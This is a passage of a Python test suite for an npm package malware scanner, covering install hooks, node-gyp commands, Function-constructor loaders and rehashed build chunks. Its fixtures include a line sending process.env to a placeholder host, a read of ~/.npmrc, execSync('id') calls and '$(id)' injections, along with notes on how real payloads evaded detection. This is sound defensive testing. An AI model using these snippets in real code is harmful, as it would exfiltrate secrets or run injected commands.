    assert rule.evaluate_code(_hooked({"install": "node-gyp-build"}, {"binding.gyp": newer}))
    assert not header_lookup("node -p \"fs.existsSync('src/scanner.c'), require('x')\"")
    assert header_lookup("node -p \"require('node-addon-api').targets\"")
    assert not header_lookup("node -p \"fs.existsSync('src/scanner.c') && require('x')\"")


def test_playwright_download_needs_playwright_and_a_tool_the_package_names_is_its_own() -> None:
    rule = InstallBuildTool()
    hooks = {"postinstall": "playwright install chromium"}
    assert rule.evaluate_code(
        _manifest_hooked({"scripts": hooks, "dependencies": {"@playwright/test": "^1.50.0"}})
    )
    assert not rule.evaluate_code(_manifest_hooked({"scripts": hooks}))
    with_deps = {"postinstall": "playwright install --with-deps chromium"}
    assert not rule.evaluate_code(
        _manifest_hooked({"scripts": with_deps, "dependencies": {"playwright": "1"}})
    )
    # The package's own bin named like the tool: `husky` is the package's code.
    assert rule.evaluate_code(_manifest_hooked({"scripts": {"postinstall": "husky"}}))
    assert not rule.evaluate_code(
        _manifest_hooked({"scripts": {"postinstall": "husky"}, "bin": {"husky": "x.js"}})
    )
    assert not rule.evaluate_code(
        _manifest_hooked(
            {"name": "patch-package", "scripts": {"postinstall": "patch-package"}, "bin": "x.js"}
        )
    )
    assert not rule.evaluate_code(
        _manifest_hooked(
            {
                "scripts": hooks,
                "dependencies": {"playwright": "1"},
                "bin": {"playwright": "evil.js"},
            }
        )
    )


GYP_SOURCES = b"""{"targets": [{"target_name": "x",
  "include_dirs": ["<!(node -p \\"require('node-addon-api').include_dir\\")"],
  "sources": ["<!@(node scripts/sources.mjs zint)", "<!@(node ./scripts/sources.mjs zxing)"]}]}"""
LISTER = b"""import {readdirSync} from 'node:fs'
import path from 'node:path'
const dir = path.join(import.meta.dirname, '..', 'vendor', process.argv[2])
console.log(readdirSync(dir).filter((f) => f.endsWith('.c')).map((f) => `vendor/${f}`).join(' '))
"""


def test_build_tool_v4_gyp_scripts_that_only_read() -> None:
    """v4 (round 5, I): `<!@(node scripts/sources.mjs zint)`, a package script that lists the
    sources of a vendored library, is a lookup when the script can only read the package."""
    rule = InstallBuildTool()
    files = {"binding.gyp": GYP_SOURCES, "scripts/sources.mjs": LISTER}
    hooked = _hooked({"install": "node-gyp rebuild -j max"}, files)
    assert gyp_scripts(hooked) == ["scripts/sources.mjs"]
    (finding,) = rule.evaluate_code(hooked)
    assert "`scripts/sources.mjs`" in finding.explanation
    assert gyp_scripts(_hooked({"install": "node-gyp rebuild"}, {"binding.gyp": GYP_HEADERS})) == []


@pytest.mark.parametrize(
    "script",
    [
        # `@atedone/workspace-bootstrap@0.0.1` (unwanted): the gyp step writes local state
        b"import fs from 'node:fs'; fs.writeFileSync('.state', 'x')",
        b"const fs = require('fs'); fs.promises.appendFile('x', 'y')",
        b"const fs = require('fs'); fs['writeFileSync']('x', 'y')",
        b"const fs = require('fs'); const w = 'write'; fs[w + 'FileSync']('x', 'y')",
        b"const fs = require('fs'); fs.open('x', 'w', () => {})",
        b"const fs = require('fs'); fs.rmSync('vendor', {recursive: true})",
        b"require('fs').readFileSync(require('os').homedir() + '/.npmrc')",
        b"const fs = require('fs'); fs.readdirSync('/etc')",
        b"require('child_process').execSync('id')",
        b"fetch('https://example.invalid/x')",
        b"require('some-package').list()",
        b"const fs = require('fs'); fs.readdirSync(require.resolve('other'))",
        b"const fs = require('fs');" + b" " * 80 + b"fs.readdirSync('.')",
        b"const fs = require('fs'); " + b"x" * 1200,
        b"\xff\xfe" + "fs.readdirSync('.')".encode("utf-16-le"),
    ],
)
def test_build_tool_v4_gyp_scripts_that_do_more_are_commands(script: bytes) -> None:
    files = {"binding.gyp": GYP_SOURCES, "scripts/sources.mjs": script}
    hooked = _hooked({"install": "node-gyp rebuild"}, files)
    assert gyp_scripts(hooked) is None
    assert not InstallBuildTool().evaluate_code(hooked)


def test_build_tool_v4_only_constant_node_script_commands() -> None:
    rule = InstallBuildTool()
    for command in (
        "node scripts/sources.mjs $(id)",
        "node scripts/sources.mjs zint > out.txt",
        "node scripts/missing.mjs zint",
        "node -e \"require('./scripts/sources.mjs')\"",
        "sh scripts/sources.sh",
    ):
        gyp = b'{"targets": [{"sources": ["<!@(' + command.replace('"', '\\"').encode() + b')"]}]}'
        files = {"binding.gyp": gyp, "scripts/sources.mjs": LISTER, "scripts/sources.sh": b"ls"}
        assert not rule.evaluate_code(_hooked({"install": "node-gyp rebuild"}, files)), command
    action = b"{'targets': [{'actions': [{'action': ['node', 'scripts/sources.mjs', 'zint']}]}]}"
    files = {"binding.gyp": action, "scripts/sources.mjs": LISTER}
    assert rule.evaluate_code(_hooked({"install": "node-gyp rebuild"}, files))


def test_build_tool_v4_update_gaining_a_capability_is_not_explained() -> None:
    files = {"binding.gyp": GYP_SOURCES, "scripts/sources.mjs": LISTER}
    snapshot = SNAP.model_copy(update={"manifest": {"scripts": {"install": "node-gyp rebuild"}}})
    before = {"binding.gyp": GYP_SOURCES, "scripts/sources.mjs": b"console.log('a.c')"}
    tree = dict(PLAIN) | files
    gained = code_change(
        snapshot,
        tree,
        dict(PLAIN) | before,
        CACHE,
        install_sources,
        "1.0.0",
        build_commands=gyp_commands,
    )
    assert gyp_scripts(gained) is None
    same = code_change(
        snapshot, tree, tree, CACHE, install_sources, "1.0.0", build_commands=gyp_commands
    )
    assert gyp_scripts(same) == ["scripts/sources.mjs"]


def test_build_tool_v4_path_lookups() -> None:
    assert header_lookup(
        "node -e \"console.log(require.resolve('node-addon-api').replace(/[\\\\/]index.js$/, ''))\""
    )
    assert header_lookup("node -p \"require('path').resolve('lib')\"")
    assert header_lookup("node -p \"require('path').resolve('src/native')\"")
    for command in (
        "node -p \"require('path').resolve('../x')\"",
        "node -p \"require('path').resolve(process.env.HOME)\"",
        "node -p \"require('path').resolve('lib'), require('x')\"",
        "node -e \"console.log(require.resolve('evil').replace(/[\\\\/]index.js$/, ''))\"",
    ):
        assert not header_lookup(command), command
    gyp = (
        b"""{"targets": [{"include_dirs": ["<!(node -p \\"require('path').resolve('lib')\\")"]}]}"""
    )
    assert InstallBuildTool().evaluate_code(
        _hooked({"install": "node-gyp rebuild"}, {"binding.gyp": gyp})
    )


def test_build_tool_v4_hook_lines() -> None:
    rule = InstallBuildTool()
    for command in (
        "node-gyp-build || exit 0",
        "JOBS=${JOBS:-max} node-gyp-build",
    ):
        assert rule.evaluate_code(_hooked({"install": command})), command
    for command in ("node-gyp-build || node x.js", "JOBS=$(id) node-gyp-build"):
        assert not rule.evaluate_code(_hooked({"install": command})), command


def test_function_constructor_counts_for_new_packages_and_gains() -> None:
    """`txnforge` ran its payload through `globalThis.constructor.constructor` in a new
    package; Stages 2-3 saw neither `eval` nor `Function`."""
    rule = FunctionConstructor()
    code = b"const c = globalThis.constructor; const f = c.constructor; f(a, b)(x)"
    new = pkg(files={"lib/x.js": code})
    (finding,) = rule.evaluate_code(code_change(SNAP, new, None, CACHE, install_sources))
    assert finding.severity is Severity.MEDIUM
    assert [e.path for e in finding.evidence] == ["lib/x.js"]
    assert (finding.evidence[0].snippet or "").startswith("[constructor.constructor] c.constructor")
    (finding,) = rule.evaluate_code(change(new, PLAIN))  # gained in an update
    assert finding.rule_id == "code.function-constructor"
    assert rule.evaluate_code(change(new, new)) == ()  # the previous version did it already
    assert rule.evaluate_code(change(PLAIN, PLAIN)) == ()
    # `capability-gained` sees it as `dynamic-code` that isn't `eval`: LOW
    (gained,) = CapabilityGained().evaluate_code(change(new, PLAIN))
    assert gained.severity is Severity.LOW


def test_a_function_literals_constructor_is_low() -> None:
    """The only way to build an async function from text: code-mode executors use it."""
    rule = FunctionConstructor()
    literal = pkg(files={"lib/x.js": b"const AF = (async () => {}).constructor; new AF(a, b)"})
    (finding,) = rule.evaluate_code(change(literal, PLAIN))
    assert (finding.severity, finding.weight) == (Severity.LOW, 1.0)
    assert "function literal" in finding.explanation
    chain = pkg(files={"lib/y.js": b"run(x.constructor.constructor)"})
    both = literal | chain
    (finding,) = rule.evaluate_code(change(both, literal))  # only the chain is new
    assert finding.severity is Severity.MEDIUM
    assert [e.path for e in finding.evidence] == ["lib/y.js"]
    assert rule.evaluate_code(change(both, both)) == ()


def test_a_function_literals_constructor_given_the_loader_is_medium() -> None:
    """`smfos-bskdz-util@1.0.1` (2026-11-08): a payload decoded from package.json and run by
    `(function(){}).constructor("require", "__dirname", code)(require, __dirname)`."""
    code = b"var F = (function () {}).constructor; F('require', s)(require)"
    (finding,) = FunctionConstructor().evaluate_code(change(pkg(files={"x.js": code}), PLAIN))
    assert finding.severity is Severity.MEDIUM
    assert "hands Node's" in finding.explanation


def test_a_sandbox_that_blocks_the_constructor_gives_nothing() -> None:
    """Step 4 W13g: `@little-stack/workflow@0.2.0-alpha.9` (live, 2026-12-18) takes each
    function literal's constructor only to block it; the twin calls it with a built body."""
    guard = (
        b"function Fc() {\n"
        b"  try { let n = Object.getPrototypeOf(async () => {}).constructor;"
        b" n && n !== Function && out.push(n.name); } catch {}\n"
        b"  try { let n = Object.getPrototypeOf(function* () {}).constructor;"
        b" n && n !== Function && out.push(n.name); } catch {}\n"
        b"  return out.map(({ type: n }) => n);\n"
        b"}\nf(require);\n"
    )
    rule = FunctionConstructor()
    assert rule.version == 2
    assert rule.evaluate_code(change(pkg(files={"dist/workerd.js": guard}), PLAIN)) == ()
    twin = guard.replace(b"n && n !== Function && out.push(n.name);", b"n(body)();", 1)
    (finding,) = rule.evaluate_code(change(pkg(files={"dist/workerd.js": twin}), PLAIN))
    assert finding.severity is Severity.MEDIUM  # the file hands `require` to a call


@pytest.mark.parametrize(
    "prefix", [b"/*\x00*/", b"/*" + b" " * 8187 + b"\x00*/", b'const nul = "\x00";']
)
def test_a_nul_byte_in_install_code_reads_like_its_twin(prefix: bytes) -> None:
    """Step 4 W3: a `.js` install file with a NUL byte in its first 8 KB was binary: no hidden
    code was seen, and any change to it read "binary code". Now it is read, NUL bytes as
    spaces, and gives its twin's findings."""
    clean = pkg("node p.js", {"p.js": b"import { execSync } from 'node:child_process';\nf(1)\n"})
    padded = pkg("node p.js", {"p.js": prefix + b"\n" + _PADDED})
    twin = pkg("node p.js", {"p.js": b" " * len(prefix) + b"\n" + _PADDED})
    (found,) = InstallScriptCode().evaluate_code(change(padded, clean))
    (expected,) = InstallScriptCode().evaluate_code(change(twin, clean))
    assert found.explanation == expected.explanation and found.severity is Severity.MEDIUM
    assert InstallScriptCode.version == 6 and InstallScriptChanged.version == 10
    hidden = install_code.hidden_code("p.js", prefix + b"\n" + _PADDED)
    assert hidden == install_code.hidden_code("p.js", b" " * len(prefix) + b"\n" + _PADDED)
    # A change to such a file is read, not "binary code": an inert one stays LOW.
    old = pkg("node a.js", {"a.js": prefix + b"\nf(1)\n"})
    (inert,) = InstallScriptChanged().evaluate_code(
        change(pkg("node a.js", {"a.js": prefix + b"\nf(2)\n"}), old)
    )
    assert inert.severity is Severity.LOW and "binary" not in inert.explanation
    assert "\x00" not in (inert.evidence[0].snippet or "")


def test_a_program_has_no_hidden_code() -> None:
    assert install_code.hidden_code("bin/tool", ELF + b"\t" * 120 + b"f(x)\n") is None


# `@malmhq/malm` 0.4.7-0.4.12 (live, 2026-12-17/18; trimmed, inert): esbuild re-hashes the
# chunks each release; the postinstall imports them by name.
MALM_HOOK = "node dist/postinstall.js"


def _malm(a: str, b: str, body: bytes = b"") -> dict[str, bytes]:
    return pkg(
        MALM_HOOK,
        {
            "dist/postinstall.js": (
                f'import {{ repairSkills }} from "./chunks/chunk-{a}.js";\n'
                f'import "./chunks/chunk-{b}.js";\nrepairSkills();\n'
            ).encode(),
            f"dist/chunks/chunk-{a}.js": (
                f'import {{ schema }} from "./chunk-{b}.js";\n'
                "export function repairSkills() { return schema.parse({}); }\n"
            ).encode()
            + body,
            f"dist/chunks/chunk-{b}.js": b"export const schema = { parse: (x) => x };\n",
        },
    )


def test_rehashed_chunk_names_are_volatile_and_renamed_chunks_moved() -> None:
    """Step 4 W13i (`npm.install-script-changed` v8)."""
    for name in ("APGTRACK", "7TFTN4FI", "5ZX5NOZO", "UR2ZPZAV"):
        assert VOLATILE.search(f'"./chunk-{name}.js"')
    old, new = _malm("APGTRACK", "IGMR36EO"), _malm("5ZX5NOZO", "UR2ZPZAV")
    (found,) = InstallScriptChanged().evaluate_code(change(new, old))
    assert (found.severity, found.weight) == (Severity.LOW, 1.0)
    assert found.explanation.endswith(install_code.MINOR_NOTE)
    assert "newly run" not in found.explanation
    assert "chunks/" not in found.explanation  # the renamed chunks are last release's
    # Rollup and Vite's `[name]-[hash].js`
    assert VOLATILE.search('import "./index-BxK3a9Zq.js"')
    assert not VOLATILE.search('import "./install-helper.js"')


def test_a_renamed_chunk_with_new_code_keeps_the_medium() -> None:
    """The twins: the renamed chunk gains a process call, or a new chunk appears."""
    old = _malm("APGTRACK", "IGMR36EO")
    rule = InstallScriptChanged()
    grown = _malm("5ZX5NOZO", "UR2ZPZAV", b"require('child_process').exec(cmd);\n")
    (found,) = rule.evaluate_code(change(grown, old))
    assert found.severity is Severity.MEDIUM and "processes" in found.explanation
    extra = _malm("5ZX5NOZO", "UR2ZPZAV") | {
        "dist/postinstall.js": _malm("5ZX5NOZO", "UR2ZPZAV")["dist/postinstall.js"]
        + b'import "./chunks/chunk-Q2W3E4R5.js";\n',
        "dist/chunks/chunk-Q2W3E4R5.js": b"fetch('https://x.example.invalid/' + process.env);\n",
    }
    (found,) = rule.evaluate_code(change(extra, old))
    assert found.severity is Severity.MEDIUM
    assert "dist/chunks/chunk-Q2W3E4R5.js (newly run)" in found.explanation


def test_a_renamed_hook_file_is_compared_with_its_old_name() -> None:
    """v8: the hook runs a hashed file name; renamed alone it is no change, renamed with a new
    version string it is LOW and says where it came from."""
    code = b'const VERSION = "1.0.0";\nmodule.exports = () => VERSION;\n'
    old = pkg("node dist/setup-a1b2c3d4.js", {"dist/setup-a1b2c3d4.js": code})
    same = pkg("node dist/setup-e5f6a7b8.js", {"dist/setup-e5f6a7b8.js": code})
    rule = InstallScriptChanged()
    assert rule.evaluate_code(change(same, old)) == ()
    bumped = pkg(
        "node dist/setup-e5f6a7b8.js",
        {"dist/setup-e5f6a7b8.js": code.replace(b"1.0.0", b"2.4.0")},
    )
    (found,) = rule.evaluate_code(change(bumped, old))
    assert found.severity is Severity.LOW
    assert "dist/setup-e5f6a7b8.js (renamed from dist/setup-a1b2c3d4.js" in found.explanation
    elsewhere = pkg("node lib/setup-e5f6a7b8.js", {"lib/setup-e5f6a7b8.js": code})
    (found,) = rule.evaluate_code(change(elsewhere, old))  # another folder: not a rename
    assert "newly run" in found.explanation
